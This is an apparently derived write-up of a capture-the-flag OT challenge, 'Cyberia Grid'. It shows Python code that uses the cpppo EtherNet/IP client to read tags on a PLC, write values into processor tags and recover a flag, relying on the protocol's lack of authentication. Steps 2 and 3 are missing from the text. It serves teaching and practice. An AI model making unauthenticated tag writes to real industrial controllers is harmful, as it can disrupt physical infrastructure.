# Cyberia Grid

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-52711CE165371B25`
> Repository: EspilonOrg/EspilonCTF-2026-Writeups
> Original path: OT/Cyberia_Grid/README.md
> Source: https://github.com/EspilonOrg/EspilonCTF-2026-Writeups/blob/23430d6c1e622139d47cd4e4a7b1ec588f711588/OT/Cyberia_Grid/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `xor`
**Platform:** Unknown
**Difficulty:** medium

## Description

Cyberia is not just a nightclub. An industrial PLC controller manages the building power infrastructure over EtherNet/IP. The previous owner — rumored to be connected to the Knights of the Eastern Calculus — added extra tags that do not correspond to any physical equipment. Read the tags. Find the hidden data. The Psyche Processor awaits activation. EtherNet/IP: tcp/:44818 Format: <REDACTED_FLAG>

## Concept

Zone_Basement_Power = 0 is the first hint that something is hidden underground The 0x1337 constant is a recurring hacker reference across the OT challenges The PLC scan cycle polling pattern mirrors real industrial controller behavior EtherNet/IP has no built-in authentication — anyone can read/write tags on the network

## Objective

Reproduce the documented solution for Cyberia Grid and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Using the cpppo EtherNet/IP client:
- python
- from cpppo.server.enip.get_attribute import proxy_simple as device
- with device(host="", port=44818) as via:
- Read infrastructure tags
- zone_main = via.read("Zone_Main_Power")
- zone_vip = via.read("Zone_VIP_Power")
- zone_bsmt = via.read("Zone_Basement_Power") # = 0 (OFF — suspicious)

## Tools

python, git

## Phases

### enumeration: Step 1 — Connect and enumerate tags

Using the cpppo EtherNet/IP client: Observation: Zone_Basement_Power = 0 — the basement is OFF. This is the first hint that something is hidden underground.

```python
from cpppo.server.enip.get_attribute import proxy_simple as device

with device(host="", port=44818) as via:
    # Read infrastructure tags
    zone_main   = via.read("Zone_Main_Power")
    zone_vip    = via.read("Zone_VIP_Power")
    zone_bsmt   = via.read("Zone_Basement_Power")  # = 0 (OFF — suspicious)
    sound_db    = via.read("Sound_System_dB")       # = 95
    bpm         = via.read("BPM")                   # = 140
    lighting    = [via.read(f"Lighting_Main[{i}]") for i in range(8)]
    # = [255, 200, 180, 150, 100, 80, 60, 40]

    # Read hidden tags
    kids        = [via.read(f"KIDS_Subject[{i}]") for i in range(16)]
    cipher      = [via.read(f"Knights_Cipher[{i}]") for i in range(4)]
    # cipher = [0x4B, 0x6E, 0x69, 0]  -- 4th byte missing
    psyche_st   = via.read("Psyche_Status")         # = "DORMANT"
```

### analysis: Step 4 — Activate the Psyche Processor

Write the derived values:

```python
with device(host="", port=44818) as via:
    for i, val in enumerate([140, 95, 17, 4919]):
        via.write(via.parameter_substitution(f"Psyche_Processor[{i}]"), val)
```

### flag_recovery: Step 5 — Wait one scan cycle and read the flag

After ~500ms (one PLC scan cycle):

```python
import time
time.sleep(0.6)

with device(host="", port=44818) as via:
    flag = via.read("Decoded_Output")
    print(flag)

    # Also: Knights_Cipher[3] is now populated: 0x67 = 'g' → key = "Knig"
```

## Source

- Repository: `EspilonOrg/EspilonCTF-2026-Writeups`
- Path: `OT/Cyberia_Grid/README.md`
- Commit: `23430d6c1e622139d47cd4e4a7b1ec588f711588`
- URL: https://github.com/EspilonOrg/EspilonCTF-2026-Writeups/blob/23430d6c1e622139d47cd4e4a7b1ec588f711588/OT/Cyberia_Grid/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
